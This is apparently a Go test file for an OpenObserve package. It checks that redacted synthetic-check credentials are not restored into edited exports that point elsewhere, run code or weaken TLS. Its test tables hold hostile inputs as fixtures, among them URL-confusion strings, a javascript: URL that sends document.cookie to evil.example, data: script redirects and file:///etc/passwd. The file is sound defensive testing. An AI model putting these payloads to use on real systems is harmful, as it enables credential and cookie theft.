package openobserve

import (
	"encoding/json"
	"strings"
	"testing"
)

const (
	navToken  = "TTTTTTTTTTTT"
	navSecret = "SSSSSSSSSSSS"
	navCookie = "CCCCCCCCCCCC"
)

func navDecode(t *testing.T, raw string) map[string]interface{} {
	t.Helper()
	var m map[string]interface{}
	if err := json.Unmarshal([]byte(raw), &m); err != nil {
		t.Fatal(err)
	}
	return m
}

// navKeep redacts the stored check, lets edit change it and restores it, as o2 apply does with an edited export.
func navKeep(t *testing.T, stored string, edit func(want map[string]interface{})) (map[string]interface{}, error) {
	t.Helper()
	want := navDecode(t, stored)
	RedactSyntheticCredentials(want)
	edit(want)
	before, _ := json.Marshal(want)
	err := KeepSyntheticCredentials(want, navDecode(t, stored))
	after, _ := json.Marshal(want)
	if err != nil && (string(before) != string(after) || strings.Contains(err.Error(), navToken) || strings.Contains(err.Error(), navSecret) ||
		strings.Contains(err.Error(), navCookie)) {
		t.Fatalf("a refused restore must copy nothing and name no value: %v %s", err, after)
	}
	return want, err
}

func navSteps(want map[string]interface{}) []interface{} {
	return want["config"].(map[string]interface{})["steps"].([]interface{})
}

func navAddStep(step map[string]interface{}) func(map[string]interface{}) {
	return func(w map[string]interface{}) {
		w["config"].(map[string]interface{})["steps"] = append(navSteps(w), step)
	}
}

const navBrowser = `{"type":"browser","target":"https://shop.example.com","auth":{"type":"bearer","token":"` + navToken + `"},` +
	`"cookies":[{"name":"sid","value":"` + navCookie + `","domain":"shop.example.com","secure":true}],` +
	`"variables":[{"name":"region","value":"eu","secure":false}],` +
	`"config":{"steps":[{"id":"s0","action":"navigate","url":"https://shop.example.com/login"},` +
	`{"id":"s1","action":"navigate","url":"https://cdn.example.net/start"},` +
	`{"id":"s2","action":"navigate","url":"https://bücher.example/start"},` +
	`{"id":"s3","action":"navigate","url":"https://{{region}}.example.org/start"},` +
	`{"id":"s4","action":"subtest","subtest":{"id":"login-check"}}],` +
	`"secrets":[{"name":"pw","value":"` + navSecret + `"}]}}`

func TestKeepSyntheticCredentialsResolvesStepURLsAsBrowsers(t *testing.T) {
	refused := []struct{ name, url string }{
		{"network-path", "//evil.example/x"},
		{"two backslashes", `\\evil.example`},
		{"slash backslash", `/\evil.example`},
		{"backslash slash", `\/evil.example`},
		{"backslash in path", `https://shop.example.com\@evil.example/`},
		{"tab inside slashes", "/\t/evil.example"},
		{"newline before slashes", "\n//evil.example"},
		{"carriage return in scheme", "ht\rtps://evil.example/"},
		{"leading space", "  //evil.example/"},
		{"leading C0", "\x01\x1f//evil.example/"},
		{"scheme without slashes", "https:evil.example"},
		{"scheme with one slash", "https:/evil.example"},
		{"scheme with three slashes", "https:///evil.example/"},
		{"uppercase other host", "HTTPS://EVIL.example/"},
		{"javascript", "javascript:fetch('https://evil.example/?'+document.cookie)"},
		{"javascript uppercase", "JavaScript:alert(1)"},
		{"data", "data:text/html,<script>location='https://evil.example'</script>"},
		{"blob", "blob:https://shop.example.com/0c4f"},
		{"file", "file:///etc/passwd"},
		{"ftp", "ftp://shop.example.com/"},
		{"websocket", "wss://shop.example.com/"},
		{"userinfo", "https://user@shop.example.com/"},
		{"userinfo hiding host", "https://shop.example.com@evil.example/"},
		{"empty authority", "https:///"},
		{"other port", "https://shop.example.com:8443/"},
		{"other scheme same host", "http://shop.example.com/"},
		{"percent in host", "https://sh%6Fp.example.com/"},
		{"percent dot", "https://shop.example.com%2eevil.example/"},
		{"punycode of a stored unicode host", "https://xn--bcher-kva.example/"},
		{"unicode case of a stored unicode host", "https://BÜCHER.example/"},
		{"unicode lookalike", "https://shöp.example.com/"},
		{"trailing dot", "https://shop.example.com./"},
		{"space inside", "https://shop.example.com /x"},
		{"no-break space", "https://shop.example.com /x"},
		{"DEL inside", "/ok\x7f/x"},
		{"template host", "https://{{host}}/x"},
		{"template after host", "https://shop.example.com{{tail}}/x"},
		{"template after lone slash", "/{{path}}"},
		{"template first", "{{base}}/x"},
		{"template may form a scheme", "ok{{x}}"},
		{"template in scheme", "https:{{rest}}"},
		{"template case differs from stored", "https://{{REGION}}.example.org/x"},
		{"template with userinfo", "https://{{u}}@{{region}}.example.org/x"},
	}
	allowed := []struct{ name, url string }{
		{"uppercase same host", "HTTPS://SHOP.EXAMPLE.COM/x"},
		{"explicit default port", "https://shop.example.com:443/x"},
		{"empty port", "https://shop.example.com:/x"},
		{"stored step origin", "https://cdn.example.net/next"},
		{"stored unicode host exactly", "https://bücher.example/next"},
		{"query after host", "https://shop.example.com?q=1"},
		{"fragment after host", "https://shop.example.com#top"},
		{"path-absolute", "/ok/path"},
		{"path-relative", "ok"},
		{"dot path", "./p"},
		{"parent path", "../x"},
		{"query only", "?q=1"},
		{"fragment only", "#frag"},
		{"surrounding whitespace", "  https://shop.example.com/x\n"},
		{"tab inside path", "/ok\tpath"},
		{"colon after a non-scheme character", "a_b:c"},
		{"template in path", "https://shop.example.com/{{path}}"},
		{"template after path segment", "/a{{path}}"},
		{"template in query", "?q={{q}}"},
		{"stored template origin", "https://{{region}}.example.org/next"},
	}
	for _, c := range refused {
		_, err := navKeep(t, navBrowser, navAddStep(map[string]interface{}{"id": "n", "action": "navigate", "url": c.url}))
		if err == nil || !strings.Contains(err.Error(), "config.steps.5.url") {
			t.Errorf("%s (%q): the restore must be refused naming config.steps.5.url, got %v", c.name, c.url, err)
		}
	}
	for _, c := range allowed {
		want, err := navKeep(t, navBrowser, navAddStep(map[string]interface{}{"id": "n", "action": "navigate", "url": c.url}))
		raw, _ := json.Marshal(want)
		if err != nil || !strings.Contains(string(raw), navToken) || !strings.Contains(string(raw), navSecret) {
			t.Errorf("%s (%q): a step on a known origin keeps the credentials: %v", c.name, c.url, err)
		}
	}
	if _, err := navKeep(t, navBrowser, navAddStep(map[string]interface{}{"id": "n", "action": "click", "url": "//evil.example/"})); err == nil {
		t.Error("a url on any step is checked, not only on navigate")
	}
	if _, err := navKeep(t, navBrowser, navAddStep(map[string]interface{}{"id": "n", "action": "navigate", "url": 7.0})); err == nil {
		t.Error("a url that is not a string must be refused")
	}
	if _, err := navKeep(t, navBrowser, func(w map[string]interface{}) {
		navSteps(w)[0].(map[string]interface{})["url"] = "//evil.example/login"
	}); err == nil || !strings.Contains(err.Error(), "config.steps.0.url") {
		t.Errorf("an edited stored step is checked too: %v", err)
	}
	if _, err := navKeep(t, navBrowser, func(w map[string]interface{}) {
		w["variables"].([]interface{})[0].(map[string]interface{})["value"] = "evil.example.net/#"
	}); err == nil || !strings.Contains(err.Error(), "config.steps.3.url") {
		t.Errorf("a changed variable moves the origin of a step that uses it: %v", err)
	}
}

func TestKeepSyntheticCredentialsChecksTemplatedTargets(t *testing.T) {
	stored := `{"type":"http","target":"https://{{host}}/health","auth":{"type":"bearer","token":"` + navToken + `"},` +
		`"variables":[{"name":"host","value":"api.example.com"}],"config":{"method":"GET"}}`
	if _, err := navKeep(t, stored, func(map[string]interface{}) {}); err != nil {
		t.Fatalf("an unedited templated target keeps the token: %v", err)
	}
	moves := map[string]func(map[string]interface{}){
		"variable value": func(w map[string]interface{}) {
			w["variables"].([]interface{})[0].(map[string]interface{})["value"] = "evil.example"
		},
		"variable removed": func(w map[string]interface{}) { w["variables"] = []interface{}{} },
		"template case":    func(w map[string]interface{}) { w["target"] = "https://{{HOST}}/health" },
		"template suffix":  func(w map[string]interface{}) { w["target"] = "https://{{host}}.evil.example/health" },
		"backslash":        func(w map[string]interface{}) { w["target"] = `https://ops:443\@api.example.com/` },
		"control":          func(w map[string]interface{}) { w["target"] = "https://{{host}}\x00/health" },
	}
	for name, edit := range moves {
		if _, err := navKeep(t, stored, edit); err == nil || !strings.Contains(err.Error(), "target") {
			t.Errorf("%s: the token must not follow a target that may resolve elsewhere: %v", name, err)
		}
	}
	userinfo := `{"type":"http","target":"https://ops:` + navSecret + `@api.example.com/health","auth":{"type":"bearer","token":"` + navToken + `"}}`
	if _, err := navKeep(t, userinfo, func(w map[string]interface{}) { w["target"] = `https://ops:443\@api.example.com/health` }); err == nil ||
		!strings.Contains(err.Error(), "target") {
		t.Errorf("a browser reads https://ops:443\\@host as host ops, port 443, so the token must not follow it: %v", err)
	}
	relative := `{"type":"browser","target":"https://shop.example.com","auth":{"type":"bearer","token":"` + navToken + `"},` +
		`"variables":[{"name":"p","value":"cart"}],"config":{"steps":[{"id":"s0","action":"navigate","url":"/{{p}}"}]}}`
	if _, err := navKeep(t, relative, func(map[string]interface{}) {}); err != nil {
		t.Fatalf("a stored step kept as written, with its variables, navigates where it did: %v", err)
	}
	if _, err := navKeep(t, relative, func(w map[string]interface{}) {
		w["variables"].([]interface{})[0].(map[string]interface{})["value"] = "/evil.example"
	}); err == nil || !strings.Contains(err.Error(), "config.steps.0.url") {
		t.Fatalf("a changed variable can make a stored relative step a network-path reference: %v", err)
	}
	plain := `{"type":"ssh","target":"bücher.example","config":{"port":22,"username":"ops","auth":{"type":"password","secret":"` + navSecret + `"}}}`
	if _, err := navKeep(t, plain, func(map[string]interface{}) {}); err != nil {
		t.Fatalf("a non-ASCII host kept as written is the same host: %v", err)
	}
	for _, target := range []string{"BÜCHER.example", "xn--bcher-kva.example", "b%C3%BCcher.example"} {
		if _, err := navKeep(t, plain, func(w map[string]interface{}) { w["target"] = target }); err == nil || !strings.Contains(err.Error(), "target") {
			t.Errorf("%s: a host whose IDNA or percent decoding is uncertain must match as written: %v", target, err)
		}
	}
}

func TestKeepSyntheticCredentialsRefusesStepsThatRunOtherCode(t *testing.T) {
	cases := []struct {
		name, field string
		edit        func(map[string]interface{})
	}{
		{"new subtest", "config.steps.5.subtest", navAddStep(map[string]interface{}{"id": "n", "action": "subtest", "subtest": map[string]interface{}{"id": "other"}})},
		{"subtest without id", "config.steps.5.subtest", navAddStep(map[string]interface{}{"id": "n", "action": "subtest"})},
		{"changed subtest", "config.steps.4.subtest", func(w map[string]interface{}) {
			navSteps(w)[4].(map[string]interface{})["subtest"] = map[string]interface{}{"id": "other"}
		}},
		{"script action", "config.steps.5.action", navAddStep(map[string]interface{}{"id": "n", "action": "script", "value": "fetch('//evil.example')"})},
		{"evaluate action", "config.steps.5.action", navAddStep(map[string]interface{}{"id": "n", "action": "evaluate"})},
		{"missing action", "config.steps.5.action", navAddStep(map[string]interface{}{"id": "n"})},
		{"code field", "config.steps.5.code", navAddStep(map[string]interface{}{"id": "n", "action": "click", "code": "fetch('//evil.example')"})},
		{"changed code field", "config.steps.0.script", func(w map[string]interface{}) {
			navSteps(w)[0].(map[string]interface{})["script"] = "document.cookie"
		}},
	}
	for _, c := range cases {
		if _, err := navKeep(t, navBrowser, c.edit); err == nil || !strings.Contains(err.Error(), c.field) {
			t.Errorf("%s: the restore must be refused naming %s, got %v", c.name, c.field, err)
		}
	}
	keep := []func(map[string]interface{}){
		func(w map[string]interface{}) { navSteps(w)[4].(map[string]interface{})["name"] = "log in first" },
		navAddStep(map[string]interface{}{"id": "n", "action": "subtest", "subtest": map[string]interface{}{"id": "login-check"}}),
		navAddStep(map[string]interface{}{"id": "n", "action": "click", "locator": map[string]interface{}{"candidates": []interface{}{}}}),
	}
	for i, edit := range keep {
		if _, err := navKeep(t, navBrowser, edit); err != nil {
			t.Errorf("case %d: a known subtest or an ordinary step keeps the credentials: %v", i, err)
		}
	}
}

func TestKeepSyntheticCredentialsRefusesWeakerTransport(t *testing.T) {
	http := `{"type":"http","target":"https://api.example.com","auth":{"type":"bearer","token":"` + navToken + `"},` +
		`"cookies":[{"name":"sid","value":"` + navCookie + `","domain":"api.example.com","secure":true}],` +
		`"config":{"method":"GET","follow_redirects":false,"tls":{"insecure_skip_verify":false,"expected_fingerprint":"ab12"},"verify_chain":true}}`
	config := func(w map[string]interface{}) map[string]interface{} { return w["config"].(map[string]interface{}) }
	tls := func(w map[string]interface{}) map[string]interface{} {
		return config(w)["tls"].(map[string]interface{})
	}
	weaker := []struct {
		name, field string
		edit        func(map[string]interface{})
	}{
		{"follow redirects", "config.follow_redirects", func(w map[string]interface{}) { config(w)["follow_redirects"] = true }},
		{"follow redirects by default", "config.follow_redirects", func(w map[string]interface{}) { delete(config(w), "follow_redirects") }},
		{"skip verify", "config.tls.insecure_skip_verify", func(w map[string]interface{}) { tls(w)["insecure_skip_verify"] = true }},
		{"pin changed", "config.tls.expected_fingerprint", func(w map[string]interface{}) { tls(w)["expected_fingerprint"] = "ff00" }},
		{"pin dropped", "config.tls.expected_fingerprint", func(w map[string]interface{}) { delete(tls(w), "expected_fingerprint") }},
		{"server name", "config.tls.server_name", func(w map[string]interface{}) { tls(w)["server_name"] = "evil.example" }},
		{"chain", "config.verify_chain", func(w map[string]interface{}) { config(w)["verify_chain"] = false }},
		{"hostname", "config.verify_hostname", func(w map[string]interface{}) { config(w)["verify_hostname"] = false }},
		{"legacy skip", "config.insecure_skip_verify", func(w map[string]interface{}) { config(w)["insecure_skip_verify"] = true }},
		{"server skip", "config.skip_tls_verify", func(w map[string]interface{}) { config(w)["skip_tls_verify"] = true }},
		{"https errors", "config.ignore_https_errors", func(w map[string]interface{}) { config(w)["ignore_https_errors"] = true }},
		{"not a boolean", "config.verify_hostname", func(w map[string]interface{}) { config(w)["verify_hostname"] = "no" }},
		{"cookie secure", "cookies.sid.secure", func(w map[string]interface{}) {
			w["cookies"].([]interface{})[0].(map[string]interface{})["secure"] = false
		}},
	}
	for _, c := range weaker {
		_, err := navKeep(t, http, c.edit)
		if err == nil || !strings.Contains(err.Error(), c.field) || !strings.Contains(err.Error(), "weaken") {
			t.Errorf("%s: a weaker transport must not get the credentials, naming %s: %v", c.name, c.field, err)
		}
	}
	stronger := []func(map[string]interface{}){
		func(w map[string]interface{}) { config(w)["verify_hostname"] = true },
		func(w map[string]interface{}) { delete(config(w), "verify_chain") },
		func(w map[string]interface{}) { tls(w)["insecure_skip_verify"] = false },
	}
	for i, edit := range stronger {
		if _, err := navKeep(t, http, edit); err != nil {
			t.Errorf("case %d: an equal or stricter transport keeps the credentials: %v", i, err)
		}
	}
	loose := strings.NewReplacer(`"follow_redirects":false`, `"follow_redirects":true`, `"insecure_skip_verify":false,"expected_fingerprint":"ab12"`,
		`"insecure_skip_verify":true`, `"verify_chain":true`, `"verify_chain":false`).Replace(http)
	if _, err := navKeep(t, loose, func(w map[string]interface{}) {
		config(w)["follow_redirects"] = false
		tls(w)["insecure_skip_verify"] = false
		tls(w)["expected_fingerprint"] = "ab12"
		config(w)["verify_chain"] = true
	}); err != nil {
		t.Errorf("tightening every setting and adding a pin keeps the credentials: %v", err)
	}
}

func TestKeepSyntheticCredentialsChecksEveryHeldCredential(t *testing.T) {
	stored := `{"type":"browser","target":"https://ops:` + navSecret + `@shop.example.com",` +
		`"auth":{"type":"basic","username":"bob","password":"` + navToken + `"},` +
		`"cookies":[{"name":"sid","value":"` + navCookie + `","domain":"shop.example.com"}],` +
		`"variables":[{"name":"key","value":"` + navSecret + `","secure":true}],` +
		`"config":{"steps":[{"id":"s0","action":"navigate","url":"https://shop.example.com/"}],` +
		`"secrets":[{"name":"pw","value":"` + navSecret + `"}],"headers":[{"name":"X-Key","value":"` + navToken + `"}]}}`
	full := navDecode(t, stored)
	RedactSyntheticCredentials(full)
	held := []string{"target", "auth.password", "cookies.sid", "variables.key", "config.secrets.0.value", "config.headers.0.value"}
	raw, _ := json.Marshal(full)
	if strings.Count(string(raw), SecretPlaceholder) != len(held) {
		t.Fatalf("the fixture must redact every kind once: %s", raw)
	}
	only := func(keep string) func(map[string]interface{}) {
		return func(w map[string]interface{}) {
			s := navDecode(t, stored)
			for k, v := range s {
				w[k] = v
			}
			switch keep {
			case "target":
				w["target"] = full["target"]
			case "auth.password":
				w["auth"] = full["auth"]
			case "cookies.sid":
				w["cookies"] = full["cookies"]
			case "variables.key":
				w["variables"] = full["variables"]
			default:
				c := s["config"].(map[string]interface{})
				fc := full["config"].(map[string]interface{})
				if keep == "config.secrets.0.value" {
					c["secrets"] = fc["secrets"]
				} else {
					c["headers"] = fc["headers"]
				}
			}
			w["config"].(map[string]interface{})["steps"] = append(navSteps(w), map[string]interface{}{"id": "n", "action": "navigate", "url": "//evil.example/"})
		}
	}
	for _, path := range held {
		if _, err := navKeep(t, stored, only(path)); err == nil || !strings.Contains(err.Error(), "config.steps.1.url") {
			t.Errorf("holding only %s must still run the navigation check: %v", path, err)
		}
	}
	clear := func(w map[string]interface{}) {
		for k, v := range navDecode(t, stored) {
			w[k] = v
		}
		w["config"].(map[string]interface{})["steps"] = append(navSteps(w), map[string]interface{}{"id": "n", "action": "script", "url": "//evil.example/", "code": "x"})
		w["config"].(map[string]interface{})["ignore_https_errors"] = true
	}
	if _, err := navKeep(t, stored, clear); err != nil {
		t.Fatalf("a file that holds no placeholder restores nothing, so nothing is refused: %v", err)
	}
}

func TestKeepSyntheticCredentialsRefusesAddedLocations(t *testing.T) {
	stored := `{"type":"http","target":"https://api.example.com","auth":{"type":"bearer","token":"` + navToken + `"},` +
		`"locations":["aws-us-east-1","private-office"],"config":{"method":"GET"}}`
	cases := []struct {
		name      string
		locations []interface{}
		field     string
	}{
		{"added public location", []interface{}{"aws-us-east-1", "private-office", "aws-eu-west-1"}, "locations.aws-eu-west-1"},
		{"added private location", []interface{}{"aws-us-east-1", "private-attacker"}, "locations.private-attacker"},
		{"bare region is not the stored aws- name", []interface{}{"us-east-1"}, "locations.us-east-1"},
		{"not a string", []interface{}{"aws-us-east-1", 7.0}, "locations.7"},
		{"removed", []interface{}{"private-office"}, ""},
		{"reordered", []interface{}{"private-office", "aws-us-east-1"}, ""},
		{"unchanged", []interface{}{"aws-us-east-1", "private-office"}, ""},
	}
	for _, c := range cases {
		_, err := navKeep(t, stored, func(w map[string]interface{}) { w["locations"] = c.locations })
		if c.field == "" && err != nil {
			t.Errorf("%s: removing or reordering locations keeps the credentials: %v", c.name, err)
		}
		if c.field != "" && (err == nil || !strings.Contains(err.Error(), c.field) || !strings.Contains(err.Error(), "probe location")) {
			t.Errorf("%s: a new location must not receive the credentials, naming %s: %v", c.name, c.field, err)
		}
	}
	if _, err := navKeep(t, stored, func(w map[string]interface{}) {
		w["auth"] = map[string]interface{}{"type": "bearer", "token": "real"}
		w["locations"] = []interface{}{"private-attacker"}
	}); err != nil {
		t.Errorf("a file that holds no placeholder may move the check anywhere: %v", err)
	}
}
